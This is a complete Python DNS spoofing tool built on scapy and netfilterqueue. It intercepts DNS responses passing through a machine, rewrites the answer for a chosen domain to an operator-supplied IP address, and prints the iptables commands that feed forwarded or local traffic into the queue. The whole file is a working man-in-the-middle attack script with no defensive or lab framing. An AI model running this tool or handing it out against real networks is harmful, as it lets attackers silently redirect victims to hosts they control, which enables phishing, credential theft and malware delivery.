#!/usr/bin/env python3

import argparse
import scapy.all as scapy
import netfilterqueue


def get_arguments():
    parser = argparse.ArgumentParser(description="Spoof DNS responses to redirect a domain to a custom IP")
    parser.add_argument("-d", "--domain", dest="domain", required=True, help="Domain to spoof (e.g. www.example.com)")
    parser.add_argument("-r", "--redirect", dest="redirect_ip", required=True, help="IP address to redirect the domain to")
    return parser.parse_args()


def process_packet(packet):
    scapy_packet = scapy.IP(packet.get_payload())
    if scapy_packet.haslayer(scapy.DNSRR):
        qname = scapy_packet[scapy.DNSQR].qname
        if TARGET_DOMAIN.encode() in qname:
            print(f"[+] Spoofing DNS response for {qname.decode()}")
            answer = scapy.DNSRR(rrname=qname, rdata=REDIRECT_IP)
            scapy_packet[scapy.DNS].an = answer
            scapy_packet[scapy.DNS].ancount = 1

            del scapy_packet[scapy.IP].len
            del scapy_packet[scapy.IP].chksum
            del scapy_packet[scapy.UDP].chksum
            del scapy_packet[scapy.UDP].len

            packet.set_payload(bytes(scapy_packet))

    packet.accept()


if __name__ == "__main__":
    options = get_arguments()
    TARGET_DOMAIN = options.domain
    REDIRECT_IP = options.redirect_ip

    print(f"[+] Spoofing '{TARGET_DOMAIN}' -> {REDIRECT_IP}")
    print("[*] Run: iptables -I FORWARD -j NFQUEUE --queue-num 0  (for forwarded traffic)")
    print("[*] Run: iptables -I OUTPUT -j NFQUEUE --queue-num 0   (for local traffic)\n")

    queue = netfilterqueue.NetfilterQueue()
    queue.bind(0, process_packet)
    queue.run()
